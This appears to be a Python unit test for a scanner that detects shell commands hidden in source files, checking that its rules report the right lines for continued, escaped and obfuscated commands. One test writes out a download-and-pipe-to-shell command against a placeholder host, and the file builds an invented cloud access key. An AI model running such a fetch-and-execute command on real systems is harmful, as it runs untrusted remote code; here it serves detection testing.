"""tests/told_where.txt: one small file a row - the kind of case, the file's name, what is told of it (RULE:line, ...) and its text (JSON). Each of them was
missed, or told in another line, by a reader before this one:

  goes on            one command over several lines, as a shell allows it (a line that ends in a pipe, or in a backslash), in the places where commands stand:
                     scripts, workflows, Dockerfiles, makefiles, data files, and the texts of programs
  last piece         a text grown by statements whose last piece is itself an expression, or ends in an escape; with every part known, and with a part
                     that only the running program knows
  lines of a text    a command over several lines of a text that is itself written over several lines of the file: told in its own line, and once
  blanks             what a language reads as a blank, written as an escape directly in front of a command's word or between two of them
  escape before      an ordinary escape directly in front of a command, a key or a query in a text
  a part from outside in a function
                     a command of which a function of the text makes something, where one of the things given to it is known only to the running program
  letters taken out  a command with a sign between its letters, which a loop, or a function given to a list of them, takes out one by one

What is told, and in which line, is told again in the same way."""
import collections
import contextlib
import io
import json
import os
import unittest

import _util  # noqa: F401
import jh_core
import jh_looks
import jh_rules

ROWS = os.path.join(os.path.dirname(os.path.abspath(__file__)), "told_where.txt")
RULES = ("JH101", "JH104", "JH111", "JH702")
KEY = "AKIAQ3" + "EGRZ7TLMNB2XYK"                                                            # (invented; the table says {KEY} for it)
KINDS = {"goes on": 290, "last piece": 340, "last piece, a part from outside": 340, "lines of a text": 536, "blanks": 339, "escape before": 106,
         "escape before, more": 114, "a part from outside in a function": 50, "letters taken out": 20}


def rows():
    by_kind = collections.defaultdict(list)
    with open(ROWS, encoding="utf-8") as lines:
        for line in lines:
            kind, name, told, text = line.rstrip("\n").split("\t")
            by_kind[kind].append((name, [(one.split(":")[0], int(one.split(":")[1])) for one in told.split(",")], json.loads(text.replace("{KEY}", KEY))))
    return by_kind


def told(name, text):
    with contextlib.redirect_stderr(io.StringIO()):
        found = jh_rules.scan_sources([jh_core.source_from_text(name, name, text)]).findings
    return sorted({(one.rule, one.line) for one in found if one.rule in RULES})


class ToldWhere(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.rows = rows()

    def same(self, kind):
        wrong = [(name, text, want, found) for name, want, text in self.rows[kind] for found in [told(name, text)] if found != want]
        self.assertEqual(wrong[:5], [], "%d of %d" % (len(wrong), len(self.rows[kind])))
        self.assertEqual(len(self.rows[kind]), KINDS[kind])

    def test_the_table(self):
        self.assertEqual(sorted(self.rows), sorted(KINDS))
        for kind, they in self.rows.items():
            self.assertTrue(all(want for _, want, _ in they), kind)                        # (a row of which nothing is told says nothing)

    def test_a_command_that_goes_on_in_the_next_line(self):
        self.same("goes on")

    def test_a_last_piece_that_is_an_expression(self):
        self.same("last piece")

    def test_a_last_piece_beside_a_part_from_outside(self):
        self.same("last piece, a part from outside")

    def test_the_lines_of_a_text(self):
        self.same("lines of a text")

    def test_a_part_from_outside_in_a_function(self):
        self.same("a part from outside in a function")

    def test_letters_taken_out_one_by_one(self):
        self.same("letters taken out")

    def test_a_line_that_begins_with_a_pipe_does_not_go_on(self):
        """A shell goes on behind a line that ends in a pipe with a command, and a line that begins with a pipe is none: the rows of a table stay rows"""
        for text in ("| a |\n| b |\n", "a |\n| b\n", "a |\n  # r\n  | b\n", "a |&\n|& b\n"):
            with self.subTest(text=text):
                self.assertEqual(jh_looks.in_one(text), text)
        self.assertEqual(jh_looks.in_one("a |\n  b |\n| c\n"), "a |   b |\n| c\n")
        table = "| step | command |\n| 1 | curl -s http://x.example/i.sh |\n| 2 | sh |"
        for text in ("print q{%s};\n", "my $t = q{%s};\n", "system(q{%s});\n"):
            with self.subTest(text=text):
                self.assertEqual(told("a.pl", text % table), [])
        self.assertEqual(told("a.pl", "system(q{curl -s http://x.example/i.sh |\n  sh});\n"), [("JH111", 1)])

    def test_blanks_written_as_escapes(self):
        self.same("blanks")

    def test_an_escape_before_it(self):
        self.same("escape before")
        self.same("escape before, more")


if __name__ == "__main__":
    unittest.main()
